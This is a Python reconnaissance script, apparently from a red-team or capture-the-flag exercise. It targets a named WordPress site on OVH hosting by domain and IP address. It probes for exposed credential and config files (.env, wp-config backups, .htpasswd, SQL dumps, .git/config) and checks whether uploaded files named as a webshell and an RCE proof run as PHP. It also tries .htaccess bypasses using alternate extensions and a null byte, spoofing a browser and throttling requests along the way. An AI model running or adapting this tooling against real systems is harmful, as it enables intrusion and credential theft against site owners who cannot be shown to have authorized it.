#!/usr/bin/env python3
"""
Authorized Red Team CTF - Check alternative PHP execution paths and misconfigurations
Target: maguen-cyber.fr (WordPress 6.9.1, OVH shared hosting)
"""

import ssl
import socket
import time
import sys

HOST = 'maguen-cyber.fr'
IP = '146.59.209.152'
PORT = 443

# Standard 403 content-length on this server
STANDARD_403_CL = 199

def create_ssl_context():
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.set_ciphers('ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-ECDSA-CHACHA20-POLY1305')
    return ctx

def make_request(path, method='GET', extra_headers=None):
    """Make an HTTPS request and return (status, headers_dict, body_preview)"""
    ctx = create_ssl_context()
    sock = socket.create_connection((IP, PORT), timeout=30)
    ssock = ctx.wrap_socket(sock, server_hostname=HOST)

    headers = f"{method} {path} HTTP/1.1\r\nHost: {HOST}\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\nAccept: */*\r\nConnection: close\r\n"
    if extra_headers:
        for k, v in extra_headers.items():
            headers += f"{k}: {v}\r\n"
    headers += "\r\n"

    ssock.sendall(headers.encode())

    response = b""
    try:
        while True:
            chunk = ssock.recv(4096)
            if not chunk:
                break
            response += chunk
            if len(response) > 50000:
                break
    except socket.timeout:
        pass
    finally:
        ssock.close()

    # Parse response
    try:
        header_end = response.index(b"\r\n\r\n")
        header_part = response[:header_end].decode('utf-8', errors='replace')
        body = response[header_end+4:]
    except ValueError:
        header_part = response.decode('utf-8', errors='replace')
        body = b""

    # Extract status code
    status_line = header_part.split('\r\n')[0]
    try:
        status = int(status_line.split(' ')[1])
    except (IndexError, ValueError):
        status = 0

    # Extract content-length from headers
    cl = len(body)
    for line in header_part.split('\r\n'):
        if line.lower().startswith('content-length:'):
            try:
                cl = int(line.split(':', 1)[1].strip())
            except ValueError:
                pass

    # Extract content-type
    ct = ''
    for line in header_part.split('\r\n'):
        if line.lower().startswith('content-type:'):
            ct = line.split(':', 1)[1].strip()

    # Body preview
    body_preview = body[:500].decode('utf-8', errors='replace')

    return status, cl, ct, header_part, body_preview

def is_interesting(status, cl):
    """Flag responses that aren't standard 404 or standard 403 (CL=199)"""
    if status == 404:
        return False
    if status == 403 and cl == STANDARD_403_CL:
        return False
    return True

def check_path(path, method='GET', extra_headers=None, description=''):
    """Check a single path and report findings"""
    try:
        status, cl, ct, headers, body_preview = make_request(path, method, extra_headers)
        interesting = is_interesting(status, cl)
        flag = " *** INTERESTING ***" if interesting else ""
        
        print(f"[{method}] {path}")
        print(f"  Status: {status} | CL: {cl} | CT: {ct}{flag}")
        if description:
            print(f"  Purpose: {description}")
        
        if interesting:
            # Show more detail for interesting responses
            print(f"  Body preview: {body_preview[:200]}")
            print(f"  --- Full headers ---")
            for line in headers.split('\r\n')[:15]:
                print(f"    {line}")
            print()
        elif status != 404:
            print(f"  Body preview: {body_preview[:100]}")
        
        print()
        return status, cl, interesting
    except Exception as e:
        print(f"[{method}] {path}")
        print(f"  ERROR: {e}")
        print()
        return 0, 0, False

def main():
    interesting_findings = []
    request_count = 0
    delay = 13  # seconds between requests

    # ===== SECTION 1: .user.ini checks =====
    print("=" * 80)
    print("SECTION 1: .user.ini checks (PHP configuration override files)")
    print("=" * 80)
    print()

    user_ini_paths = [
        ('/.user.ini', 'Root .user.ini - could override PHP settings'),
        ('/wp-content/.user.ini', 'wp-content .user.ini'),
        ('/wp-content/uploads/.user.ini', 'uploads .user.ini'),
        ('/wp-content/uploads/forminator/.user.ini', 'forminator uploads .user.ini'),
    ]

    for path, desc in user_ini_paths:
        if request_count > 0:
            print(f"  [waiting {delay}s...]\n")
            time.sleep(delay)
        status, cl, interesting = check_path(path, 'HEAD', description=desc)
        request_count += 1
        if interesting:
            interesting_findings.append((path, 'HEAD', status, cl, desc))

    # ===== SECTION 2: PHP handler misconfiguration - GIF as PHP =====
    print("=" * 80)
    print("SECTION 2: Forminator uploaded files - check for PHP execution")
    print("=" * 80)
    print()

    gif_paths = [
        '/wp-content/uploads/forminator/portfolio-alice.gif',
        '/wp-content/uploads/forminator/cv-sophie-bernard.gif',
        '/wp-content/uploads/forminator/rce-proof.gif',
        '/wp-content/uploads/forminator/webshell.gif',
    ]

    for path in gif_paths:
        print(f"  [waiting {delay}s...]\n")
        time.sleep(delay)
        # Try as normal GET
        status, cl, interesting = check_path(path, 'GET', description='GIF file - check if PHP executes')
        request_count += 1
        if interesting:
            interesting_findings.append((path, 'GET', status, cl, 'GIF possibly executing as PHP'))

    # Also try with Accept: image/gif header
    print("  --- Retrying with Accept: image/gif header ---\n")
    for path in gif_paths[:2]:  # Just check first two with image accept
        print(f"  [waiting {delay}s...]\n")
        time.sleep(delay)
        status, cl, interesting = check_path(path, 'GET',
            extra_headers={'Accept': 'image/gif, image/*'},
            description='GIF with image Accept header')
        request_count += 1
        if interesting:
            interesting_findings.append((path, 'GET+Accept:image', status, cl, 'GIF with image header'))

    # ===== SECTION 3: OVH-specific paths =====
    print("=" * 80)
    print("SECTION 3: OVH-specific paths and WordPress debug/cache files")
    print("=" * 80)
    print()

    ovh_paths = [
        ('/ovhconfig', 'OVH PHP config (no dot)'),
        ('/.ovhconfig', 'OVH PHP version config file'),
        ('/cgi-bin/', 'CGI bin directory'),
        ('/cgi-bin/php', 'CGI PHP binary'),
        ('/cgi-bin/php8.2', 'CGI PHP 8.2 binary'),
        ('/.well-known/security.txt', 'Security contact info'),
        ('/.well-known/change-password', 'Password change endpoint'),
        ('/wp-content/debug.log', 'WordPress debug log - may contain sensitive info!'),
        ('/wp-content/wp-cache-config.php', 'Cache config - may expose DB creds'),
        ('/wp-content/advanced-cache.php', 'Advanced cache dropin'),
        ('/wp-content/object-cache.php', 'Object cache dropin'),
        ('/wp-content/db.php', 'Database dropin - custom DB handler'),
        ('/error_log', 'Root error log'),
        ('/wp-content/error_log', 'wp-content error log'),
        ('/wp-content/uploads/error_log', 'uploads error log'),
    ]

    for path, desc in ovh_paths:
        print(f"  [waiting {delay}s...]\n")
        time.sleep(delay)
        status, cl, interesting = check_path(path, 'GET', description=desc)
        request_count += 1
        if interesting:
            interesting_findings.append((path, 'GET', status, cl, desc))

    # ===== SECTION 4: Backup and config files =====
    print("=" * 80)
    print("SECTION 4: WordPress backup/config file enumeration")
    print("=" * 80)
    print()

    backup_paths = [
        ('/wp-config.php.bak', 'wp-config backup'),
        ('/wp-config.php~', 'wp-config editor backup'),
        ('/wp-config.old', 'wp-config old version'),
        ('/.wp-config.php.swp', 'vim swap file for wp-config'),
        ('/wp-config.txt', 'wp-config as text'),
        ('/wp-config.php.save', 'wp-config save file'),
        ('/wp-config.php.orig', 'wp-config original'),
        ('/wp-config.bak', 'wp-config backup (no .php)'),
        ('/backup.sql', 'SQL database backup'),
        ('/database.sql', 'SQL database dump'),
        ('/dump.sql', 'SQL dump'),
        ('/.git/config', 'Git config - repo exposure'),
        ('/.env', 'Environment variables file'),
        ('/.htpasswd', 'Apache password file'),
    ]

    for path, desc in backup_paths:
        print(f"  [waiting {delay}s...]\n")
        time.sleep(delay)
        status, cl, interesting = check_path(path, 'GET', description=desc)
        request_count += 1
        if interesting:
            interesting_findings.append((path, 'GET', status, cl, desc))

    # ===== SECTION 5: Extension-based .htaccess bypass attempts =====
    print("=" * 80)
    print("SECTION 5: .htaccess bypass - alternative extensions in forminator")
    print("=" * 80)
    print()

    # Try various extensions that might bypass .htaccess rules
    bypass_paths = [
        ('/wp-content/uploads/forminator/.htaccess', 'Forminator .htaccess rules'),
        ('/wp-content/uploads/.htaccess', 'Uploads .htaccess rules'),
        ('/wp-content/uploads/forminator/portfolio-alice.gif.php', 'GIF.php extension trick'),
        ('/wp-content/uploads/forminator/portfolio-alice.gif%00.php', 'Null byte extension trick'),
        ('/wp-content/uploads/forminator/portfolio-alice.phtml', 'phtml extension'),
        ('/wp-content/uploads/forminator/portfolio-alice.pht', 'pht extension'),
        ('/wp-content/uploads/forminator/portfolio-alice.php5', 'php5 extension'),
        ('/wp-content/uploads/forminator/portfolio-alice.shtml', 'shtml extension (SSI)'),
    ]

    for path, desc in bypass_paths:
        print(f"  [waiting {delay}s...]\n")
        time.sleep(delay)
        status, cl, interesting = check_path(path, 'GET', description=desc)
        request_count += 1
        if interesting:
            interesting_findings.append((path, 'GET', status, cl, desc))

    # ===== SUMMARY =====
    print("\n" + "=" * 80)
    print("SUMMARY OF INTERESTING FINDINGS")
    print("=" * 80)
    print(f"\nTotal requests made: {request_count}")
    print(f"Interesting findings: {len(interesting_findings)}")
    print()

    if interesting_findings:
        for path, method, status, cl, desc in interesting_findings:
            print(f"  [{method}] {path}")
            print(f"    Status: {status} | CL: {cl}")
            print(f"    Description: {desc}")
            print()
    else:
        print("  No interesting findings (all returned 404 or standard 403).")
    
    print("\nDone.")

if __name__ == '__main__':
    main()
